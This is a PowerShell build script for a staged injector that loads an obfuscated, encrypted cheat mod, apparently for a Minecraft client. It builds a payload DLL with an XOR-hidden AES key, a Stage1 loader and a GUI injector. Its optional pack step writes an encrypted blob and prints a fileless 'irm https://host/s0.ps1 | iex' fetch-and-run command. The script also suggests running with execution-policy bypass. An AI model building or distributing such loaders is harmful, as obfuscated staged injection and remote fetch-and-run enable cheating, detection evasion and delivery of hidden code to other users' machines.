param(
    [string]$CheatDir = "",
    [switch]$SkipMod,
    [string]$Jdk = "",
    [switch]$Pack,
    [switch]$Demo,
    [string]$Pass = "etherial-2026",
    [string]$Watermark = "",
    [string]$KeyFile = ""
)

$ErrorActionPreference = "Stop"
$root  = $PSScriptRoot
$build = Join-Path $root "build"
New-Item -ItemType Directory -Force -Path $build | Out-Null

if (-not $CheatDir) {
    $CheatDir = (Resolve-Path (Join-Path $root "..\EtherialGost1.21.11")).Path
}

# ---- mod jar (remapped client jar; tests are not part of the injector) ----
if (-not $SkipMod) {
    Write-Host "[*] gradle remapJar"
    Push-Location $CheatDir
    try { & .\gradlew.bat remapJar } finally { Pop-Location }
    if ($LASTEXITCODE -ne 0) { throw "gradle remapJar failed ($LASTEXITCODE)" }
}

$jar = Join-Path $CheatDir "build\libs\EtherialGhost-1.21.11-1.0.1.jar"
if (-not (Test-Path $jar)) { throw "mod jar not found: $jar" }
Write-Host "[*] mod jar: $jar"

# ---- JDK 21 (javac --release 21 + jni.h) ----
if (-not $Jdk) {
    $candidates = @()
    $candidates += Get-ChildItem "C:\Program Files\Eclipse Adoptium" -Directory -Filter "jdk-21*" -ErrorAction SilentlyContinue |
        Sort-Object Name -Descending | ForEach-Object { $_.FullName }
    if ($env:JAVA_HOME) { $candidates += $env:JAVA_HOME }
    foreach ($c in $candidates) {
        if (Test-Path (Join-Path $c "bin\javac.exe")) { $Jdk = $c; break }
    }
}
if (-not $Jdk -or -not (Test-Path (Join-Path $Jdk "include\jni.h"))) {
    throw "JDK 21 with include\jni.h not found; pass -Jdk <path>"
}
Write-Host "[*] jdk: $Jdk"

# ---- protection settings ----
if (-not $Watermark) {
    $Watermark = if ($env:WATERMARK) { $env:WATERMARK } else { "ETHERIA-LOCAL-BUILD" }
}
if (-not $KeyFile) { $KeyFile = Join-Path $root "payload\payload.key" }

# ASM jars come from the Gradle cache (same version the mod's Loom build uses).
$asmRoot = Join-Path $env:USERPROFILE ".gradle\caches\modules-2\files-2.1\org.ow2.asm"
function Find-AsmJar([string]$artifact) {
    $dir = Join-Path $asmRoot $artifact
    if (-not (Test-Path $dir)) { throw "ASM artifact missing: $dir" }
    $cand = Get-ChildItem $dir -Recurse -File -Filter "$artifact-*.jar" -ErrorAction SilentlyContinue |
        Where-Object { $_.BaseName -match "^$([regex]::Escape($artifact))-\d" } |
        Sort-Object { try { [version](($_.BaseName -split '-', 2)[1]) } catch { [version]"0.0" } } -Descending |
        Select-Object -First 1
    if (-not $cand) { throw "ASM jar missing for $artifact" }
    return $cand.FullName
}
$asmJars = @()
foreach ($n in @("asm", "asm-tree", "asm-commons", "asm-util", "asm-analysis")) {
    $asmJars += Find-AsmJar $n
}
$asmCp = $asmJars -join ";"
Write-Host "[*] asm: $($asmJars[0])"

$stage    = Join-Path $env:LOCALAPPDATA "Temp\etherial_stage"
$toolsOut = Join-Path $env:LOCALAPPDATA "Temp\etherial_tools"
Remove-Item -Recurse -Force $stage, $toolsOut -ErrorAction SilentlyContinue
New-Item -ItemType Directory -Force -Path $stage, $toolsOut | Out-Null

# ---- compile build-time tools (obfuscator + payload cipher) ----
Write-Host "[*] compiling protection tools"
& (Join-Path $Jdk "bin\javac.exe") --release 21 -proc:none -encoding UTF-8 `
    -cp $asmCp -d $toolsOut `
    (Join-Path $CheatDir "tools\Obfuscator.java") `
    (Join-Path $CheatDir "tools\PayloadCipher.java")
if ($LASTEXITCODE -ne 0) { throw "protection tool compile failed ($LASTEXITCODE)" }

# ---- obfuscate the mod (class rename + string encryption + watermark) ----
$obfJar = Join-Path $stage "mod.jar"
Write-Host "[*] obfuscating mod (watermark: $Watermark)"
& (Join-Path $Jdk "bin\java.exe") -cp "$toolsOut;$asmCp" Obfuscator $jar $obfJar $Watermark
if ($LASTEXITCODE -ne 0) { throw "mod obfuscation failed ($LASTEXITCODE)" }

# ---- payload key: stable across rebuilds, never embedded as plaintext ----
if (-not (Test-Path $KeyFile)) {
    Write-Host "[*] generating payload key: $KeyFile"
    $rng = [Security.Cryptography.RandomNumberGenerator]::Create()
    $keyBytes = New-Object byte[] 32
    $rng.GetBytes($keyBytes)
    $rng.Dispose()
    $hex = -join ($keyBytes | ForEach-Object { $_.ToString("x2") })
    [IO.File]::WriteAllText($KeyFile, $hex, [Text.Encoding]::ASCII)
}
$keyHex = ([IO.File]::ReadAllText($KeyFile)).Trim()
if ($keyHex -notmatch '^[0-9a-fA-F]{64}$') {
    throw "payload key must contain exactly 64 hex chars: $KeyFile"
}

# ---- AES-256-GCM encrypt (container "EGP1"|iv|ciphertext|tag) ----
$enc = Join-Path $stage "mod.enc"
Write-Host "[*] encrypting payload"
& (Join-Path $Jdk "bin\java.exe") -cp $toolsOut PayloadCipher encrypt $obfJar $enc $keyHex
if ($LASTEXITCODE -ne 0) { throw "payload encryption failed ($LASTEXITCODE)" }

# ---- payload dll (ASCII build dir: rc.exe cannot read non-ANSI paths) ----
$asciiOut = Join-Path $env:LOCALAPPDATA "Temp\etherial_payload"
New-Item -ItemType Directory -Force -Path $asciiOut | Out-Null

Write-Host "[*] generating payload key header"
# Generated inline: a nested `powershell -File` cannot resolve the non-ANSI
# project path reliably, and this is trivial enough to do in-process.
$keyBytes = for ($i = 0; $i -lt 64; $i += 2) {
    [Convert]::ToByte($keyHex.Substring($i, 2), 16)
}
$obf = for ($i = 0; $i -lt 32; $i++) {
    '0x{0:x2}' -f ($keyBytes[$i] -bxor 0x5A)
}
$hdr = @(
    '// generated by build.ps1 - do not edit',
    '#pragma once',
    'static const unsigned char kPayloadKeyXor[32] = {',
    ('    ' + ($obf -join ', ')),
    '};'
)
[IO.File]::WriteAllText((Join-Path $asciiOut "payload_key.h"),
    ($hdr -join "`r`n") + "`r`n", [Text.Encoding]::ASCII)

Write-Host "[*] building payload"
$prevEap = $ErrorActionPreference
$ErrorActionPreference = "Continue"
& (Join-Path $root "payload\build_payload.bat") $enc $asciiOut $Jdk
$payloadCode = $LASTEXITCODE
$ErrorActionPreference = $prevEap
if ($payloadCode -ne 0) { throw "payload build failed ($payloadCode)" }

Copy-Item (Join-Path $asciiOut "payload.dll") (Join-Path $build "payload.dll") -Force

# ---- stage 1 managed loader ----
$csc = Join-Path $env:WINDIR "Microsoft.NET\Framework64\v4.0.30319\csc.exe"
if (-not (Test-Path $csc)) { throw "csc.exe not found: $csc" }

Write-Host "[*] building Stage1.dll"
$prevEap = $ErrorActionPreference
$ErrorActionPreference = "Continue"
& $csc /nologo /target:library /platform:anycpu /optimize+ /debug- `
    "/out:$build\Stage1.dll" `
    "/resource:$build\payload.dll,payload.bin" `
    (Join-Path $root "loader\Stage1.cs")
$cscCode = $LASTEXITCODE
$ErrorActionPreference = $prevEap
if ($cscCode -ne 0) { throw "csc failed ($cscCode)" }

$size = [math]::Round((Get-Item (Join-Path $build "Stage1.dll")).Length / 1MB, 2)
Write-Host "[+] build\Stage1.dll ($size MB)"

# ---- gui exe (UI + Stage1 + embedded payload, single self-contained file) ----
Write-Host "[*] building EtherialInjector.exe"
$prevEap = $ErrorActionPreference
$ErrorActionPreference = "Continue"
$define = ""
if ($Demo) { $define = "/define:DEMO" }
& $csc /nologo /target:winexe /platform:anycpu /optimize+ /debug- $define `
    "/out:$build\EtherialInjector.exe" `
    "/resource:$build\payload.dll,payload.bin" `
    "/r:System.Windows.Forms.dll" "/r:System.Drawing.dll" `
    "/r:System.Core.dll" "/r:System.dll" `
    (Join-Path $root "loader\Stage1.cs") `
    (Join-Path $root "license\Json.cs") `
    (Join-Path $root "license\LicenseClient.cs") `
    (Join-Path $root "gui\Theme.cs") `
    (Join-Path $root "gui\ShaderField.cs") `
    (Join-Path $root "gui\Overlay.cs") `
    (Join-Path $root "gui\InjectorForm.cs")
$cscCode = $LASTEXITCODE
$ErrorActionPreference = $prevEap
if ($cscCode -ne 0) { throw "csc failed (gui, $cscCode)" }

$size = [math]::Round((Get-Item (Join-Path $build "EtherialInjector.exe")).Length / 1MB, 2)
Write-Host "[+] build\EtherialInjector.exe ($size MB)"

# ---- optional encrypted blob for hosting ----
if ($Pack) {
    $plain = [IO.File]::ReadAllBytes((Join-Path $build "Stage1.dll"))
    $sha   = [Security.Cryptography.SHA256]::Create()
    $key   = $sha.ComputeHash([Text.Encoding]::UTF8.GetBytes($Pass))
    $aes   = New-Object Security.Cryptography.AesManaged
    $aes.Mode = [Security.Cryptography.CipherMode]::CBC
    $aes.Padding = [Security.Cryptography.PaddingMode]::PKCS7
    $aes.Key = $key
    $aes.GenerateIV()

    $enc2 = $aes.CreateEncryptor()
    $ct   = $enc2.TransformFinalBlock($plain, 0, $plain.Length)

    $blob = New-Object byte[] (16 + $ct.Length)
    [Array]::Copy($aes.IV, 0, $blob, 0, 16)
    [Array]::Copy($ct, 0, $blob, 16, $ct.Length)

    [IO.File]::WriteAllBytes((Join-Path $build "Stage1.bin"), $blob)
    $enc2.Dispose(); $aes.Dispose(); $sha.Dispose()

    Write-Host "[+] build\Stage1.bin (AES-256-CBC, passphrase: $Pass)"
    Write-Host "    put it on any HTTPS host, then run:"
    Write-Host "    `$env:ETHERIT_URL='https://host/Stage1.bin'; `$env:ETHERIT_PASS='$Pass'; irm https://host/s0.ps1 | iex"
}

Write-Host ""
Write-Host "gui:         .\build\EtherialInjector.exe"
Write-Host "local test:  powershell -ExecutionPolicy Bypass -File .\run.ps1"
Write-Host "unload:      powershell -ExecutionPolicy Bypass -File .\run.ps1 -Unload"
Write-Host ""
Write-Host "watermark:   $Watermark"
Write-Host "payload key: $KeyFile (keep it; do not commit or share)"
